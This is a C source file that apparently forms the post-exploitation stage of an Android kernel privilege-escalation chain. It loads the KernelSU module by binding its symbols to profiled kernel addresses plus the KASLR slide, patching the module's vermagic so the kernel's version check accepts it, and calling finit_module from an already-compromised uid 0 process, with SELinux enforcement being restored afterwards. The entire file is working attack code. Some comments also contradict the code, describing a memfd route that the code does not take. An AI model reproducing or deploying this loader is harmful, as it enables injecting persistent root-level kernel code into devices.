/*
 * KernelSU module load -- the w61258 route, not `late-load`.
 *
 * Why this exists: `ksud late-load` on this ROM fails silently for this chain.
 * The measured log:
 *
 *   [ksu] ksu_info=... runtime_mode: built-in
 *   [ksu] module extract FAILED in /data/local/tmp
 *   [ksu] late-load rc=0
 *   [ksu] modules_after=0
 *
 * The shell-domain child is uid 0 but only carries 0x0e000500c0, which has no
 * DAC_OVERRIDE; /data/local/tmp is 0771 shell:shell, so uid 0 is "other" there
 * and cannot create the module file ksud tries to write.  `late-load` reports
 * success anyway.
 *
 * `New CVE/.../tools/w61258` does not use late-load at all.  It extracts the
 * module from the manager APK with the *parent's* privileges, binds the
 * module's undefined symbols to this kernel's kallsyms addresses, and calls
 * finit_module itself.  That is the path implemented here:
 *
 *   1. parent (uid 2000, owns the dir) extracts kernelsu.ko via
 *      `ksud debug extract-binary`
 *   2. every SHN_UNDEF symbol present in ksu_syms_6.1.145.h becomes
 *      SHN_ABS with value link_addr + slide  (kptr_restrict blocks kallsyms,
 *      so the addresses must come from the profile)
 *   3. memfd_create + finit_module("allow_shell=1")
 *   4. restore Enforcing
 *
 * It shares nothing with timer-native's fake-cred endgame: no FULLCAP is
 * needed because the parent does the extract, and the child only has to call
 * finit_module, which needs CAP_SYS_MODULE -- the child has it.
 */
#include "wacom.h"
#include "ksu_syms.h"

#define KO_RAW "/data/local/tmp/ksu_raw.ko"
#define KO_KMI "android14-6.1_kernelsu.ko"

static long read_file(const char *path, unsigned char **out)
{
    struct stat st;
    size_t got = 0;
    unsigned char *buf;
    int fd = open(path, O_RDONLY | O_CLOEXEC);

    if (fd < 0) {
        wlog("[!] ksu: open %s errno=%d\n", path, errno);
        return -1;
    }
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
        wlog("[!] ksu: fstat %s errno=%d size=%lld\n", path, errno,
             (long long)st.st_size);
        close(fd);
        return -1;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        wlog("[!] ksu: malloc %lld failed\n", (long long)st.st_size);
        close(fd);
        return -1;
    }
    while (got < (size_t)st.st_size) {
        ssize_t n = read(fd, buf + got, (size_t)st.st_size - got);

        if (n <= 0) {
            wlog("[!] ksu: read stopped at %zu/%lld errno=%d\n",
                 got, (long long)st.st_size, errno);
            break;
        }
        got += (size_t)n;
    }
    close(fd);
    if (got != (size_t)st.st_size) {
        free(buf);
        return -1;
    }
    *out = buf;
    return (long)got;
}

/* Section index by name, or -1. */
static int shidx(const unsigned char *b, const char *name)
{
    const Elf64_Ehdr *eh = (const Elf64_Ehdr *)b;
    const Elf64_Shdr *sh;
    const char *strs;

    if (!eh->e_shoff || eh->e_shstrndx >= eh->e_shnum)
        return -1;
    sh = (const Elf64_Shdr *)(b + eh->e_shoff);
    strs = (const char *)(b + sh[eh->e_shstrndx].sh_offset);
    for (int i = 0; i < eh->e_shnum; i++)
        if (!strcmp(strs + sh[i].sh_name, name))
            return i;
    return -1;
}

/*
 * Bind every undefined symbol we know to its runtime address.
 * Returns the number bound and reports how many were unknown.
 */
static int bind_syms(unsigned char *buf, unsigned long long slide,
                     int *missing_out)
{
    const Elf64_Ehdr *eh = (const Elf64_Ehdr *)buf;
    int si = shidx(buf, ".symtab"), ti = shidx(buf, ".strtab");
    const Elf64_Shdr *sh, *sym, *str;
    int bound = 0, missing = 0;

    if (si < 0 || ti < 0) {
        *missing_out = -1;
        return -1;
    }
    sh = (const Elf64_Shdr *)(buf + eh->e_shoff);
    sym = &sh[si];
    str = &sh[ti];
    for (size_t s = 0; s + sizeof(Elf64_Sym) <= sym->sh_size; s += sizeof(Elf64_Sym)) {
        Elf64_Sym *e = (Elf64_Sym *)(buf + sym->sh_offset + s);
        const char *name;
        int hit = 0;

        if (e->st_shndx != SHN_UNDEF || !e->st_name)
            continue;
        name = (const char *)(buf + str->sh_offset + e->st_name);
        for (size_t k = 0; k < KSU_SYM_COUNT; k++)
            if (!strcmp(name, ksu_syms[k].n)) {
                e->st_shndx = SHN_ABS;
                e->st_value = ksu_syms[k].a + slide;
                bound++;
                hit = 1;
                break;
            }
        if (!hit)
            missing++;
    }
    *missing_out = missing;
    return bound;
}

/*
 * Extract, bind and load.  Runs in the child (uid 0) but the extract itself is
 * done before it drops privileges -- see ksu_extract_module(), which the parent
 * calls.
 */
int ksu_extract_module(const char *ksud)
{
    pid_t p;

    (void)unlink(KO_RAW);
    p = fork();
    if (p == 0) {
        char *const av[] = { (char *)ksud, (char *)"debug",
                             (char *)"extract-binary", (char *)KO_KMI,
                             (char *)KO_RAW, NULL };

        execve(ksud, av, (char *const[]){ (char *)"PATH=/system/bin", NULL });
        _exit(127);
    }
    if (p < 0)
        return -1;
    {
        int st = 0;

        (void)waitpid(p, &st, 0);
        if (!WIFEXITED(st) || WEXITSTATUS(st) != 0)
            return -1;
    }
    {
        struct stat st;

        if (stat(KO_RAW, &st) != 0 || st.st_size <= 0)
            return -1;
        /*
         * ksud writes the module 0600 shell:shell.  The uid-0 child is neither
         * the owner nor in group shell, so it cannot read the file even though
         * it can traverse the directory.  That was the
         * "no extracted module to load" failure after a successful extract.
         */
        if (chmod(KO_RAW, 0644) != 0)
            wlog("[!] ksu: cannot make the module readable errno=%d\n", errno);
        wlog("[+] ksu: module extracted (%lld bytes)\n", (long long)st.st_size);
    }
    return 0;
}

/* The prepared module fd, inherited by the exec'd child.
 *
 * The parent (uid 2000) opens and reads /data/local/tmp/ksu_raw.ko, binds the
 * imports with the slide, writes the result into a memfd and leaves that fd
 * open across the exec as fd 5.  The child (uid 0) then only has to call
 * finit_module(fd) -- which is the single operation that needs CAP_SYS_MODULE.
 *
 * Doing the read in the parent removes the failure that the log showed
 * ("no extracted module to load" right after the parent had extracted 700432
 * bytes): the uid-0 child has no DAC_OVERRIDE, and nothing about reading a
 * shell-owned file should depend on it -- so rather than debug that boundary,
 * this route never crosses it.
 */
/* Where the symbol-bound, vermagic-corrected image is written. */
#define KO_STAGED "/data/local/tmp/ksu_patched.ko"

/*
 * Rewrite .modinfo so the kernel's check_modinfo() accepts the image.
 *
 * This is `patch_vermagic()` from
 * New CVE/CVE-2026-99491/upstream/CVE-2026-99491/src/ko_patch.c:750-829,
 * ported as-is; it is the function the upstream tool uses to load a KO built
 * for a different release.  The measured need:
 *
 *   module vermagic : 6.1.166-dirty SMP preempt mod_unload modversions aarch64
 *   kernel vermagic : 6.1.145-android14-11-maybe-dirty SMP ... aarch64
 *   module __versions is 0 bytes, so has_crcs is false and same_magic() does a
 *   full strcmp; the mismatch is reported as ENOEXEC (errno 8).
 *
 * The rewrite renames every existing "vermagic=" to "zermagic=" and appends a
 * correct one, relocating .modinfo to EOF because an ELF section cannot simply
 * grow in place.
 */
static int patch_modinfo(unsigned char *b, size_t len, const char *magic,
                         unsigned char **out, size_t *outlen)
{
    struct elf64_ehdr {
        unsigned char ident[16];
        unsigned short type, machine;
        unsigned int version;
        unsigned long long entry, phoff, shoff;
        unsigned int flags;
        unsigned short ehsize, phentsize, phnum, shentsize, shnum, shstrndx;
    } *eh;
    unsigned long long shoff, entsz, num, shstr, stroff, strsz;
    unsigned long long off, size, new_off;
    unsigned char *blob, *grown;
    size_t magic_len, new_size, i, idx = (size_t)-1;

    if (len < 64 || memcmp(b, "\177ELF", 4) != 0)
        return -1;
    eh = (void *)b;
    shoff = eh->shoff;
    entsz = eh->shentsize;
    num = eh->shnum;
    shstr = eh->shstrndx;
    if (!shoff || !entsz || shstr >= num || shoff + num * entsz > len)
        return -1;
    stroff = *(unsigned long long *)(b + shoff + shstr * entsz + 24);
    strsz = *(unsigned long long *)(b + shoff + shstr * entsz + 32);
    if (stroff + strsz > len)
        return -1;
    for (unsigned long long s = 0; s < num; s++) {
        unsigned long long h = shoff + s * entsz;
        unsigned name = *(unsigned *)(b + h);

        if (name < strsz && !strcmp((char *)(b + stroff + name), ".modinfo")) {
            idx = (size_t)h;
            break;
        }
    }
    if (idx == (size_t)-1)
        return -1;
    off = *(unsigned long long *)(b + idx + 24);
    size = *(unsigned long long *)(b + idx + 32);
    if (!size || off + size > len)
        return -1;

    magic_len = strlen(magic);
    new_size = (size_t)size + 10 + magic_len;
    blob = malloc(new_size);
    if (!blob)
        return -1;
    memcpy(blob, b + off, (size_t)size);
    for (i = 0; i + 9 <= (size_t)size; i++)
        if (!memcmp(blob + i, "vermagic=", 9))
            memcpy(blob + i, "zermagic=", 9);
    memcpy(blob + size, "vermagic=", 9);
    memcpy(blob + size + 9, magic, magic_len);
    blob[size + 9 + magic_len] = 0;

    new_off = len;
    grown = malloc((size_t)new_off + new_size);
    if (!grown) {
        free(blob);
        return -1;
    }
    memcpy(grown, b, len);
    memcpy(grown + new_off, blob, new_size);
    free(blob);
    *(unsigned long long *)(grown + idx + 24) = new_off;
    *(unsigned long long *)(grown + idx + 32) = new_size;

    *out = grown;
    *outlen = (size_t)new_off + new_size;
    return 0;
}

/*
 * Read the extracted KO, bind its imports and give it the kernel's vermagic,
 * then write it where the uid-0 child can read it.
 *
 * Runs in the parent (uid 2000) because that process owns /data/local/tmp; the
 * child could not create the file there (no DAC_OVERRIDE).
 */
/*
 * The vermagic string the kernel compares against.
 *
 * It is not derivable from uname() on a vendor kernel: this one appends a
 * "vivo " tag that uname() does not report.  The authoritative copy lives in
 * the Image's .rodata and is 81 bytes:
 *
 *   "6.1.145-android14-11-maybe-dirty SMP preempt mod_unload modversions aarch64 vivo "
 *
 * Rather than hardcode the vendor tag, the caller supplies an ordered list of
 * candidates -- release alone, then the known vendor variants -- and the loader
 * tries each until one is accepted.  Only a failed finit_module costs anything,
 * and its errno tells the caller to move on.
 */
static const char *const VERMAGIC_VENDOR_TAGS[] = {
    "",
    " vivo ",
    NULL,
};

/*
 * The extracted module, read and bound once.
 *
 * The vermagic candidate list needs several output images, but the read and
 * the symbol binding are identical for all of them: doing that per variant
 * re-read the 700 KB module and printed the same "symbols bound=" line twice.
 * Bind once here; each variant then only rewrites .modinfo.
 */
static unsigned char *g_ko;
static size_t g_ko_len;

static int ksu_bind_once(unsigned long long slide)
{
    int missing = 0, bound;

    if (g_ko)
        return 0;
    {
        long len = read_file(KO_RAW, &g_ko);

        if (len <= 0) {
            wlog("[!] ksu: cannot read %s\n", KO_RAW);
            return -1;
        }
        g_ko_len = (size_t)len;
    }
    bound = bind_syms(g_ko, slide, &missing);
    wlog("[*] ksu: symbols bound=%d missing=%d slide=%#llx\n", bound, missing, slide);
    if (missing != 0) {
        wlog("[!] ksu: %d import(s) have no address in the profile\n", missing);
        free(g_ko);
        g_ko = NULL;
        return -1;
    }
    return 0;
}

int ksu_prepare_module(unsigned long long slide, int variant)
{
    unsigned char *fixed = NULL;
    const char *tag;
    struct utsname u;
    char magic[512];
    size_t fixedlen = 0;
    int fd, rc = -1;

    tag = VERMAGIC_VENDOR_TAGS[variant];
    if (!tag)
        return -1;
    if (ksu_bind_once(slide) != 0)
        return -1;

    if (uname(&u) != 0) {
        wlog("[!] ksu: uname errno=%d\n", errno);
        return -1;
    }
    snprintf(magic, sizeof(magic),
             "%s SMP preempt mod_unload modversions aarch64%s", u.release, tag);
    if (patch_modinfo(g_ko, g_ko_len, magic, &fixed, &fixedlen) != 0) {
        wlog("[!] ksu: vermagic patch failed\n");
        return -1;
    }
    /* The tag is the only part that differs between variants; the full magic is
     * 100+ characters of noise on every run. */
    wlog("[*] ksu: vermagic[%d] tag=\"%s\"\n", variant, tag);

    {
        char path[64];

        snprintf(path, sizeof(path), "%s.%d", KO_STAGED, variant);
        (void)unlink(path);
        fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd < 0) {
            wlog("[!] ksu: create %s errno=%d\n", path, errno);
            free(fixed);
            return -1;
        }
        if (write(fd, fixed, fixedlen) == (ssize_t)fixedlen)
            rc = 0;
        else
            wlog("[!] ksu: write %s errno=%d\n", path, errno);
        close(fd);
        if (rc == 0) {
            (void)chmod(path, 0644);
            wlog("[+] ksu: staged variant %d (%zu bytes)\n", variant, fixedlen);
        }
    }
    free(fixed);
    return rc;
}

/* Child side: try each staged variant until one loads. */
int ksu_load_module(void)
{
    for (int v = 0; v < VERMAGIC_VARIANTS; v++) {
        char path[64];
        int fd;
        long rc;

        snprintf(path, sizeof(path), "%s.%d", KO_STAGED, v);
        fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0) {
            wlog("[*] ksu: variant %d absent\n", v);
            continue;
        }
        rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        {
            /* Capture errno immediately: it is only meaningful when rc<0, and
             * a successful call does not clear it, so reading it later shows a
             * stale value from the previous variant. */
            int e = rc == 0 ? 0 : errno;

            close(fd);
            if (rc == 0) {
                wlog("[+] ksu: finit_module accepted variant %d\n", v);
                return 0;
            }
            /* ENOEXEC means "wrong vermagic, try the next"; anything else
             * (EPERM, EKEYREJECTED, ...) will not be fixed by a retry. */
            if (e != ENOEXEC) {
                wlog("[!] ksu: finit_module v%d rc=%ld errno=%d\n", v, rc, e);
                break;
            }
            wlog("[*] ksu: finit_module v%d rejected (wrong vermagic)\n", v);
        }
    }
    return -1;
}
/* The staged, symbol-bound image is no longer needed once it is loaded. */
void ksu_release(void)
{
    free(g_ko);
    g_ko = NULL;
    g_ko_len = 0;
}

/*
 * Remove everything this chain created in /data/local/tmp.
 *
 * The parent (uid 2000, owner of the directory) does it: the uid-0 child has no
 * DAC_OVERRIDE, so /data/local/tmp at 0771 shell:shell treats it as "other" and
 * it cannot unlink there.  Called after the child exits, so the staged images
 * are already consumed.
 *
 * /data/adb/ksud is NOT touched -- that is the installed userspace and the
 * manager needs it.
 */
void ksu_cleanup(void)
{
    char path[64];

    (void)unlink(KO_RAW);
    for (int v = 0; v < VERMAGIC_VARIANTS; v++) {
        snprintf(path, sizeof(path), "%s.%d", KO_STAGED, v);
        (void)unlink(path);
    }
    (void)unlink("/data/local/tmp/ksu_stage.sh");
}
